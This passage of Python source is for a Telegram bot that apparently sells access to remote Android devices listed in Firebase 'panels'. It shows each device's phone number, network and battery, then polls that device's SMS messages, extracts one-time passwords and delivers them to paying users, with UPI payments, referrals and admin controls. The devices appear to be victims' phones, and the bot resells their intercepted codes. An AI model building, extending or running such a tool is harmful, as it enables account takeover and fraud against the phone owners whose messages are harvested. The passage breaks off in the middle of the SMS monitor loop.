    total_pages = max(1, (len(unique_items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    sess["device_page"] = page
    online_count = len(unique_items)
    offline_count = sess.get("offline_count", 0)
    text = (
        f"📞 <b>DEVICES INFO</b>\n\n"
        f"🟢 ONLINE : {online_count}\n"
        f"🔴 OFFLINE : {offline_count}\n"
        f"📊 TOTAL : {online_count + offline_count}\n\n"
        f"⚡ Tap any number below to open its details and OTP options."
    )
    await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=device_list_kb(devices, mode="online", page=page))


# ============================================================
# DEVICE VIEW
# ============================================================
def _build_device_view(device_id: str, info: dict):
    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    raw = info.get("raw") if isinstance(info.get("raw"), dict) else {}
    phone = str(info.get("phone") or "").strip()
    if not (phone and _is_valid_phone(phone)):
        phone = str(real_cid)
    online = bool(info.get("online"))
    network = raw.get("network") or raw.get("operator") or "—"
    android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"
    text = (
        f"🎴 <b>NUMBER GENERATED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"📞 <b>PHONE</b> › <code>{_esc(phone)}</code>\n"
        f"🟢 <b>STATUS</b> › {'ONLINE' if online else 'OFFLINE'}\n"
        f"🌐 <b>PANEL</b> › <code>{_esc(tag)}</code>\n"
        f"📶 <b>NETWORK</b> › {_esc(network)}\n"
        f"🤖 <b>ANDROID</b> › {_esc(android)}\n"
        f"🔋 <b>BATTERY</b> › {_esc(battery)}\n\n"
        f"╭━━ 📡 <b>MONITOR STATUS</b> ━━╮\n"
        f"✅ <b>OTP MONITOR</b> › ACTIVE\n"
        f"🔔 <b>NOTIFICATION</b> › ON\n"
        f"╰━━━━━━━━━━━━━━━━━━━━━━╯"
    )
    return text, device_actions_kb(device_id, phone=phone, mode="online" if online else "offline"), ("online" if online else "offline")


async def _show_device_view(q, context, sess, device_id: str):
    uid = q.from_user.id
    chat_id = q.message.chat_id
    info = sess.get("devices", {}).get(device_id)
    if not info:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(uid, parsed_tag)
        if fb_url:
            info = {"fb_url": fb_url, "fb_tag": parsed_tag, "real_cid": parsed_cid, "phone": "", "online": True, "raw": {}}
            sess.setdefault("devices", {})[device_id] = info
        else:
            await _safe_edit_callback_message(q, "❌ <b>Device not found.</b>\n\nPlease tap REFRESH.", parse_mode="HTML", reply_markup=connect_inline_kb(uid))
            return False
    text, markup, mode = _build_device_view(device_id, info)
    sess["current_device"] = device_id
    sess["mode"] = mode
    real_cid = info.get("real_cid", device_id)
    stop_sms_monitor(uid)
    baseline_fingerprints = set()
    try:
        baseline_pairs = await fetch_last_sms(info.get("fb_url", ""), real_cid, limit=50)
        baseline_fingerprints = {_msg_fingerprint(key, message) for key, message in baseline_pairs}
    except Exception as exc:
        logger.warning("SMS baseline unavailable: %s", exc)
    start_sms_monitor(
        context.bot, uid, chat_id, device_id, unlimited=True,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=info.get("fb_url", ""),
        phone=str(info.get("phone") or real_cid),
        fb_tag=str(info.get("fb_tag") or "?"),
    )
    await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=markup)
    return True


# ============================================================
# /start
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    first_name = update.effective_user.first_name or "User"
    username = update.effective_user.username or str(uid)

    is_first_time = (uid not in known_users) and (str(uid) not in REFERRAL_DB)

    if uid not in known_users:
        known_users.add(uid)
        _save_user_ids()
        db_queue_user(uid)

    _ensure_user_record(uid, is_new_user=is_first_time)
    _save_referral_db()
    db_queue_referral(uid)

    if update.message and update.message.text and " " in update.message.text:
        parts = update.message.text.split(maxsplit=1)
        if len(parts) > 1 and parts[1].startswith("ref_"):
            try:
                referrer_id = int(parts[1][4:])
                result = await process_referral(referrer_id, uid)
                if result["success"]:
                    try:
                        ref_msg = _bold_blockquote(
                            "🎉 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗦𝗨𝗖𝗖𝗘𝗦𝗦\n\n"
                            f"👤 @{username} 𝗝𝗢𝗜𝗡𝗘𝗗 𝗨𝗦𝗜𝗡𝗚 𝗬𝗢𝗨𝗥 𝗟𝗜𝗡𝗞\n\n"
                            f"⏳ +{format_duration_seconds(REFERRAL_SECONDS)} 𝗔𝗖𝗖𝗘𝗦𝗦 𝗔𝗗𝗗𝗘𝗗\n"
                            f"📊 𝗔𝗖𝗖𝗘𝗦𝗦 : {result.get('referrer_remaining', 'N/A')}"
                        )
                        await context.bot.send_message(chat_id=referrer_id, text=ref_msg, parse_mode="HTML")
                    except Exception:
                        pass
            except (ValueError, TypeError):
                pass

    if not await _require_access(update, context):
        return

    stop_sms_monitor(uid)
    _stop_admin_panel_live_task(uid)
    sess = await _ensure_session(uid)
    sess["devices"] = {}
    sess["current_device"] = ""
    sess["mode"] = "online"
    await _send_main_menu(context, update.effective_chat.id, first_name, uid)


# ============================================================
# GET NUMBER
# ============================================================
async def get_number_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("Loading numbers...")
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    sess = await _ensure_session(uid)
    touch_sms_monitor(uid)
    if not global_fb_list:
        await _safe_edit_callback_message(q, "⚠️ <b>No numbers available right now.</b>\n\nAdmin ne abhi koi Firebase add nahi kiya.", parse_mode="HTML", reply_markup=connect_inline_kb(uid))
        return
    if not global_device_cache.get("devices"):
        try:
            await refresh_global_device_cache()
        except Exception:
            pass
    sess["fb_list"] = list(global_fb_list)
    sess["devices"] = dict(global_device_cache.get("devices") or {})
    sess["offline_count"] = int(global_device_cache.get("offline_count", 0) or 0)
    sess["device_page"] = 0
    unique_items = _dedupe_devices(sess["devices"])
    if not unique_items:
        await _safe_edit_callback_message(q, "⚠️ <b>Abhi koi valid 10-digit online number nahi hai.</b>\n\nDevice snapshot background me refresh ho raha hai.", parse_mode="HTML", reply_markup=connect_inline_kb(uid))
        return
    await _show_cached_device_list(q, sess)


# ============================================================
# REFER & EARN / BUY ACCESS / PROFILE
# ============================================================
async def refer_earn_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    # Expired users bhi refer & earn khol sakte hain!
    uid = q.from_user.id
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{uid}"
    rec = _ensure_user_record(uid, is_new_user=False)
    ref_count = rec.get("referral_count", 0)
    text = _bold_blockquote(
        "🎯 𝗥𝗘𝗙𝗘𝗥 & 𝗘𝗔𝗥𝗡\n\n"
        "💎 𝗛𝗮𝗿 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹 𝗿𝗲𝗳𝗲𝗿𝗿𝗮𝗹 𝗽𝗲 +𝟭 𝗵𝗼𝘂𝗿 𝗙𝗥𝗘𝗘 𝗮𝗰𝗰𝗲𝘀𝘀!\n\n"
        f"👥 𝗧𝗼𝘁𝗮𝗹 𝗥𝗲𝗳𝗲𝗿𝗿𝗮𝗹𝘀 : {ref_count}\n\n"
        "🔗 𝗧𝘂𝗺𝗵𝗮𝗿𝗮 𝗥𝗲𝗳𝗲𝗿𝗿𝗮𝗹 𝗟𝗶𝗻𝗸:\n"
        f"<code>{refer_link}</code>\n\n"
        "📌 𝗔𝗰𝗰𝗲𝘀𝘀 𝘁𝗮𝗯 𝗺𝗶𝗹𝗲𝗴𝗮 𝗷𝗮𝗯 𝗱𝘂𝘀𝗿𝗮 𝗯𝗮𝗻𝗱𝗮 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝗷𝗼𝗶𝗻 𝗸𝗮𝗿𝗸𝗲 𝗯𝗼𝘁 𝘀𝘁𝗮𝗿𝘁 𝗸𝗮𝗿𝗲."
    )
    share_url = f"https://t.me/share/url?url={refer_link}&text=Join%20this%20OTP%20bot%20and%20get%20numbers%20%26%20OTP!"
    kb = InlineKeyboardMarkup([
        [copy_button("📋 COPY MY LINK", refer_link, "primary"), InlineKeyboardButton("⬆️ SHARE", url=share_url)],
        [styled_button("🔙 MENU", "menu_back", "danger")],
    ])
    await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=kb)


async def buy_access_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    # Expired users bhi BUY ACCESS khol sakte hain!
    plans = _get_pricing_plans()
    if not plans:
        text = _bold_blockquote("🛒 𝗕𝗨𝗬 𝗔𝗖𝗖𝗘𝗦𝗦\n\n⚠️ Abhi koi plan available nahi hai. Admin se contact karein.")
        kb = InlineKeyboardMarkup([[styled_button("🔙 MENU", "menu_back", "danger")]])
        await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=kb)
        return
    text = _bold_blockquote("🛒 𝗕𝗨𝗬 𝗔𝗖𝗖𝗘𝗦𝗦\n\n💎 Neeche se plan select karein:")
    rows = []
    buf = []
    for i, p in enumerate(plans):
        buf.append(styled_button(_plan_label(p), f"buy_plan:{i}", "success"))
        if len(buf) == 2:
            rows.append(buf)
            buf = []
    if buf:
        rows.append(buf)
    rows.append([styled_button("🔙 MENU", "menu_back", "danger")])
    await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(rows))


async def buy_plan_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    try:
        idx = int(q.data.split(":", 1)[1])
    except Exception:
        return
    plans = _get_pricing_plans()
    if idx < 0 or idx >= len(plans):
        await q.answer("Invalid plan.", show_alert=True)
        return
    plan = plans[idx]
    context.user_data["pending_plan"] = plan
    upi = bot_settings.get("upi_id") or "Not set (Admin se contact karein)"
    text = _bold_blockquote(
        "💳 𝗣𝗔𝗬𝗠𝗘𝗡𝗧 𝗗𝗘𝗧𝗔𝗜𝗟𝗦\n\n"
        f"📦 𝗣𝗹𝗮𝗻 : {_plan_label(plan)}\n"
        f"💰 𝗔𝗺𝗼𝘂𝗻𝘁 : ₹{plan['price']:g}\n"
        f"💳 𝗨𝗣𝗜 𝗜𝗗 : <code>{_esc(upi)}</code>\n\n"
        "📸 Payment karne ke baad **screenshot isi chat me bhejein**.\n"
        "Admin verify karke aapko access de dega."
    )
    kb = InlineKeyboardMarkup([
        [styled_button("🔙 PLANS", "buy_access", "primary"), styled_button("🏠 MENU", "menu_back", "danger")],
    ])
    qr_file_id = bot_settings.get("qr_file_id")
    if qr_file_id:
        try:
            await q.message.delete()
        except Exception:
            pass
        try:
            await context.bot.send_photo(chat_id=q.message.chat_id, photo=qr_file_id, caption=text, parse_mode="HTML", reply_markup=kb)
            return
        except Exception:
            pass
    await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=kb)


async def profile_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    first_name = q.from_user.first_name or "User"
    rec = _ensure_user_record(uid, is_new_user=False)
    ref_count = rec.get("referral_count", 0)
    remaining = "Permanent ♾️" if uid in ADMIN_IDS else format_remaining_time(uid)
    status = "Active ✅" if has_access(uid) else "Expired ❌"
    text = _bold_blockquote(
        "👤 𝗣𝗥𝗢𝗙𝗜𝗟𝗘\n\n"
        f"🆔 𝗨𝘀𝗲𝗿 𝗜𝗗 : {uid}\n"
        f"👋 𝗡𝗮𝗺𝗲 : {first_name}\n"
        f"⏳ 𝗔𝗖𝗖𝗘𝗦𝗦 : {remaining}\n"
        f"🟢 𝗦𝗧𝗔𝗧𝗨𝗦 : {status}\n"
        f"👥 𝗥𝗲𝗳𝗲𝗿𝗿𝗮𝗹𝘀 : {ref_count}"
    )
    kb = InlineKeyboardMarkup([
        [copy_button("📋 COPY USER ID", str(uid), "primary")],
        [styled_button("🔙 MENU", "menu_back", "danger")],
    ])
    await _safe_edit_callback_message(q, text, parse_mode="HTML", reply_markup=kb)


async def copy_num_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    data = q.data or ""
    val = data.split(":", 1)[1] if ":" in data else ""
    await q.answer(f"✅ Copied: {val}", show_alert=True)


# ============================================================
# ADMIN PAYMENT APPROVE / REJECT
# ============================================================
async def pay_approve_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid_admin = q.from_user.id
    if uid_admin not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer("✅ Approved!")
    try:
        parts = q.data.split(":")
        target_uid = int(parts[1])
        hours = float(parts[2])
    except Exception:
        return
    seconds = int(hours * 3600)
    _ensure_user_record(target_uid, is_new_user=False)
    grant_access(target_uid, seconds)
    remaining = format_remaining_time(target_uid)
    try:
        await context.bot.send_message(
            chat_id=target_uid,
            text=_bold_blockquote(
                "✅ 𝐏𝐀𝐘𝐌𝐄𝐍𝐓 𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃\n\n"
                f"⏳ 𝗔𝗱𝗱𝗲𝗱 𝗔𝗰𝗰𝗲𝘀𝘀 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                "🎉 Enjoy the bot!"
            ),
            parse_mode="HTML",
        )
    except Exception:
        pass
    try:
        cap = (q.message.caption or q.message.text or "") + f"\n\n✅ APPROVED by admin"
        if getattr(q.message, "photo", None):
            await q.edit_message_caption(caption=cap, parse_mode="HTML")
        else:
            await q.edit_message_text(text=cap, parse_mode="HTML")
    except Exception:
        pass


async def pay_reject_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid_admin = q.from_user.id
    if uid_admin not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return
    await q.answer("❌ Rejected!")
    try:
        target_uid = int(q.data.split(":")[1])
    except Exception:
        return
    try:
        await context.bot.send_message(
            chat_id=target_uid,
            text=_bold_blockquote(
                "❌ 𝐏𝐀𝐘𝐌𝐄𝐍𝐓 𝐑𝐄𝐉𝐄𝐂𝐓𝐄𝐃\n\n"
                "⚠️ Aapka payment screenshot verify nahi ho paya.\n"
                "Admin se contact karein."
            ),
            parse_mode="HTML",
        )
    except Exception:
        pass
    try:
        cap = (q.message.caption or q.message.text or "") + f"\n\n❌ REJECTED by admin"
        if getattr(q.message, "photo", None):
            await q.edit_message_caption(caption=cap, parse_mode="HTML")
        else:
            await q.edit_message_text(text=cap, parse_mode="HTML")
    except Exception:
        pass


# ============================================================
# ADMIN COMMAND & TEXT INPUT
# ============================================================
async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    _stop_admin_panel_live_task(uid)
    await update.message.reply_text("👑 <b>ADMIN PANEL</b>\n\nSelect an action:", parse_mode="HTML", reply_markup=admin_panel_kb())


async def admin_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list, otp_group_id
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    if uid not in ADMIN_IDS or not action:
        return
    text = (update.message.text or "").strip()

    if action == "add_plan":
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text("❌ Format: <code>&lt;hours&gt; &lt;price&gt;</code>\nExample: <code>24 20</code>", parse_mode="HTML", reply_markup=admin_back_kb())
            return
        try:
            hours = float(parts[0].strip())
            price = float(parts[1].strip())
        except Exception:
            await update.message.reply_text("❌ Invalid numbers. Example: <code>24 20</code>", parse_mode="HTML", reply_markup=admin_back_kb())
            return
        if hours <= 0 or price < 0:
            await update.message.reply_text("❌ Hours > 0 aur price >= 0 hona chahiye.")
            return
        plans = _get_pricing_plans()
        plans.append({"hours": hours, "price": price})
        bot_settings["pricing_plans"] = plans
        _save_bot_settings()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text("✅ <b>Plan Added</b>", parse_mode="HTML", reply_markup=admin_pricing_kb())
        return

    if action == "set_otp_group":
        context.user_data.pop("admin_action", None)
        otp_group_id = text
        _save_otp_group()
        test_ok = False
        try:
            await context.bot.send_message(chat_id=otp_group_id, text=_bold_blockquote("✅ OTP Group connected to EXORA OTP BOT!"), parse_mode="HTML")
            test_ok = True
        except Exception as exc:
            logger.warning("OTP group test failed: %s", exc)
        await update.message.reply_text(
            f"✅ <b>OTP Group Set</b>\n\n🆔 Group: <code>{_esc(otp_group_id)}</code>\n📨 Test Message: <code>{'Sent ✅' if test_ok else 'Failed ❌ (Check bot admin rights)'}</code>",
            parse_mode="HTML", reply_markup=admin_back_kb()
        )
        return

    if action == "admin_set_upi":
        context.user_data.pop("admin_action", None)
        bot_settings["upi_id"] = text
        _save_bot_settings()
        await update.message.reply_text(f"✅ <b>UPI ID Saved:</b> <code>{_esc(text)}</code>", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if action == "gift_single":
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text("❌ Format: <code>&lt;user_id&gt; &lt;hours&gt;</code>", parse_mode="HTML", reply_markup=admin_gift_kb())
            return
        try:
            target_uid = int(parts[0].strip())
            hours = float(parts[1].strip())
        except (ValueError, TypeError):
            await update.message.reply_text("❌ Invalid format. Example: <code>123456789 5</code>", parse_mode="HTML", reply_markup=admin_gift_kb())
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.", reply_markup=admin_gift_kb())
            return
        seconds = int(hours * 3600)
        _ensure_user_record(target_uid, is_new_user=False)
        grant_access(target_uid, seconds)
        context.user_data.pop("admin_action", None)
        remaining = format_remaining_time(target_uid)
        notified = False
        try:
            await context.bot.send_message(
                chat_id=target_uid,
                text=_bold_blockquote(
                    "🎁 𝐀𝐂𝐂𝐄𝐒𝐒 𝐆𝐈𝐅𝐓𝐄𝐃\n\n"
                    f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                    f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                    "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."
                ),
                parse_mode="HTML",
            )
            notified = True
        except Exception:
            pass
        await update.message.reply_text(
            f"✅ <b>Access Gifted</b>\n\n👤 User: <code>{target_uid}</code>\n⏳ Hours: <code>{hours:g}</code>\n📊 New Access: <code>{_esc(remaining)}</code>\n📨 Notified: <code>{'Yes' if notified else 'No'}</code>",
            parse_mode="HTML", reply_markup=admin_panel_kb()
        )
        return

    if action == "gift_all":
        try:
            hours = float(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text("❌ Invalid hours. Example: <code>5</code>", parse_mode="HTML", reply_markup=admin_gift_kb())
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.", reply_markup=admin_gift_kb())
            return
        seconds = int(hours * 3600)
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            _ensure_user_record(target_uid, is_new_user=False)
            grant_access(target_uid, seconds)
            remaining = format_remaining_time(target_uid)
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "🎁 𝐀𝐂𝐂𝐄𝐒𝐒 𝐆𝐈𝐅𝐓𝐄𝐃\n\n"
                        f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 𝗧𝗶𝗺𝗲 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                        f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}\n\n"
                        "✅ 𝗬𝗼𝘂 𝗰𝗮𝗻 𝗻𝗼𝘄 𝘂𝘀𝗲 𝘁𝗵𝗲 𝗯𝗼𝘁."
                    ),
                    parse_mode="HTML",
                )
                sent += 1
            except Exception:
                failed += 1
        await update.message.reply_text(
            f"🎁 <b>Gift All Complete</b>\n\n⏳ Hours: <code>{hours:g}</code>\n👥 Total Users: <code>{len(known_users)}</code>\n✅ Notified: <code>{sent}</code>\n❌ Failed: <code>{failed}</code>",
            parse_mode="HTML", reply_markup=admin_panel_kb()
        )
        return

    if action == "add_firebase":
        url = normalize_fb_url(text)
        if not url:
            await update.message.reply_text("❌ Invalid Firebase URL.")
            return
        if any(u == url for u, _ in global_fb_list):
            await update.message.reply_text("⚠️ Already added.", reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        if len(global_fb_list) >= MAX_FIREBASES:
            await update.message.reply_text(f"❌ Max {MAX_FIREBASES}.", reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        msg = await update.message.reply_text("⏳ Validating Firebase...")
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
        try:
            clients, _ = await _try_fetch_clients(session, url)
            ok = bool(clients)
        finally:
            await session.close()
        if not ok:
            await msg.edit_text("❌ FIREBASE DEAD / empty.", reply_markup=admin_back_kb())
            return
        new_tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((url, new_tag))
        _save_global_firebases()
        context.user_data.pop("admin_action", None)
        await refresh_global_device_cache()
        online = offline = 0
        try:
            online, offline = await fetch_counts_from_one(url, new_tag)
        except Exception:
            pass
        await msg.edit_text(
            f"✅ <b>Firebase Added</b>\n\n🔗 <code>{new_tag}</code>\n🟢 Online: <code>{online}</code>\n🔴 Offline: <code>{offline}</code>\n📊 Panels: {len(global_fb_list)}/{MAX_FIREBASES}",
            parse_mode="HTML", reply_markup=admin_panel_kb()
        )
        return

    if action == "add_channel":
        username = text
        if username.startswith("https://t.me/"):
            username = "@" + username.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
        if not re.fullmatch(r"@[A-Za-z0-9_]{5,32}", username):
            await update.message.reply_text("❌ Valid public channel username bhejein, example: @mychannel")
            return
        if any(str(c.get("id")).lower() == username.lower() for c in REQUIRED_CHANNELS):
            await update.message.reply_text("⚠️ Yeh channel already added hai.", reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        try:
            chat = await context.bot.get_chat(username)
            title = chat.title or username
        except Exception:
            await update.message.reply_text("❌ Channel nahi mila ya bot ko access nahi hai.")
            return
        REQUIRED_CHANNELS.append({"id": username, "label": title, "url": f"https://t.me/{username.lstrip('@')}"})
        _save_required_channels()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(f"✅ Force-join channel added: <b>{_esc(title)}</b>", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if action == "broadcast":
        context.user_data.pop("admin_action", None)
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid, text=text)
                sent += 1
            except Exception:
                failed += 1
        await update.message.reply_text(f"📢 Broadcast complete.\n\n✅ Sent: {sent}\n❌ Failed: {failed}", reply_markup=admin_panel_kb())


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if context.user_data.get("admin_action"):
        await admin_text_input(update, context)


async def photo_router(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message or not update.message.photo:
        return
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    if uid in ADMIN_IDS and action == "admin_set_qr":
        file_id = update.message.photo[-1].file_id
        bot_settings["qr_file_id"] = file_id
        _save_bot_settings()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text("✅ <b>QR Code Saved!</b>", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    # User payment screenshot flow
    pending = context.user_data.get("pending_plan")
    if pending and isinstance(pending, dict):
        context.user_data.pop("pending_plan", None)
        file_id = update.message.photo[-1].file_id
        hours = pending.get("hours", 0)
        price = pending.get("price", 0)
        uname = update.effective_user.first_name or "User"
        uname_tag = f"@{update.effective_user.username}" if update.effective_user.username else ""
        caption = _bold_blockquote(
            "💳 𝗡𝗘𝗪 𝗣𝗔𝗬𝗠𝗘𝗡𝗧 𝗦𝗖𝗥𝗘𝗘𝗡𝗦𝗛𝗢𝗧\n\n"
            f"👤 𝗨𝘀𝗲𝗿 : {uname} {uname_tag}\n"
            f"🆔 𝗜𝗗 : <code>{uid}</code>\n"
            f"📦 𝗣𝗹𝗮𝗻 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
            f"💰 𝗔𝗺𝗼𝘂𝗻𝘁 : ₹{price:g}\n\n"
            "👇 Admin verify karke Approve/Reject karein."
        )
        kb = InlineKeyboardMarkup([[
            styled_button("✅ APPROVE", f"pay_approve:{uid}:{hours}", "success"),
            styled_button("❌ REJECT", f"pay_reject:{uid}", "danger"),
        ]])
        sent_admin = 0
        for aid in ADMIN_IDS:
            try:
                await context.bot.send_photo(chat_id=aid, photo=file_id, caption=caption, parse_mode="HTML", reply_markup=kb)
                sent_admin += 1
            except Exception as exc:
                logger.warning("payment forward to admin %s failed: %s", aid, exc)
        if sent_admin:
            await update.message.reply_text(
                _bold_blockquote("✅ 𝐒𝐜𝐫𝐞𝐞𝐧𝐬𝐡𝐨𝐭 𝐛𝐡𝐞𝐣 𝐝𝐢𝐲𝐚 𝐠𝐚𝐲𝐚!\n\n⏳ Admin verify karke aapko access de dega."),
                parse_mode="HTML",
            )
        else:
            await update.message.reply_text("❌ Admin ko screenshot nahi bhej paye. Thodi der baad try karein.")


# ============================================================
# SMS MONITOR (OTP UNTOUCHED)
# ============================================================
async def _delete_monitor_messages(bot, uid: int, chat_id: int, message_ids=None):
    state = sms_monitor_state.get(uid, {})
    ids = list(message_ids if message_ids is not None else state.get("sent_message_ids", []))
    if not ids:
        return
    for message_id in ids:
        try:
            await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception:
            pass
    if message_ids is None:
        state["sent_message_ids"] = []


def touch_sms_monitor(uid: int):
    state = sms_monitor_state.get(uid)
    if state:
        state["last_activity"] = time.monotonic()


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    state = sms_monitor_state.get(uid)
    if state:
        bot = state.get("bot")
        chat_id = state.get("chat_id")
        if bot and chat_id:
            message_ids = list(state.get("sent_message_ids", []))
            if message_ids:
                asyncio.create_task(_delete_monitor_messages(bot, uid, chat_id, message_ids))
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "receivedTime", "sentTime", "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


async def _sms_monitor_loop(bot, uid: int, chat_id: int, device_id: str, unlimited: bool = False, baseline_fingerprints=None, fb_url: str = "", task_token=None, state: dict = None):
    started = time.monotonic()
    seen_fingerprints = set(baseline_fingerprints or ())
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    real_cid = device_id
    resolved_fb_url = fb_url
    stop_reason = None
    phone_label = (state or {}).get("phone") or ""
    fb_tag = (state or {}).get("fb_tag") or ""
    try:
        parsed_tag, real_cid = _parse_prefixed(device_id)
        if not fb_tag:
            fb_tag = parsed_tag or "FB"
        if not phone_label:
            phone_label = real_cid
        if not resolved_fb_url:
            resolved_fb_url = (state or {}).get("fb_url") or sms_monitor_state.get(uid, {}).get("fb_url") or _find_fb_url_by_tag(uid, fb_tag)
        if not resolved_fb_url:
            return
        url_with_query = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}", query='orderBy="$key"&limitToLast=50')
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")
        while True:
            if not unlimited and (time.monotonic() - started >= SMS_MONITOR_DURATION):
                break
            current_state = sms_monitor_state.get(uid)
            if current_state is None or current_state is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                last_activity = current_state.get("last_activity", started)
                if (time.monotonic() - last_activity) >= SMS_MONITOR_IDLE_TIMEOUT:
                    stop_reason = "idle"
                    break
            if uid not in ADMIN_IDS and not has_access(uid):
                stop_reason = "revoked"
                break
            data, status, err = await fb_get_json(session, url_with_query, retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                data, status, err = await fb_get_json(session, url_plain, retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue
            pairs = _newest_with_keys(data, limit=50)
            current_fps = [(k, m, _msg_fingerprint(k, m)) for k, m in pairs]
            new_msgs = [(k, m, fp) for k, m, fp in current_fps if fp not in seen_fingerprints]
            new_msgs.sort(key=lambda x: str(x[0]))
            for ts_key, m, fp in new_msgs:
                sender = _extract_msg_sender(m)
                body = _extract_msg_body(m)
                when = _extract_msg_time(m, ts_key).replace(" | ", " • ")
                otp = _extract_otp(body)
                if not otp:
                    seen_fingerprints.add(fp)
                    continue
                alert_lines = [
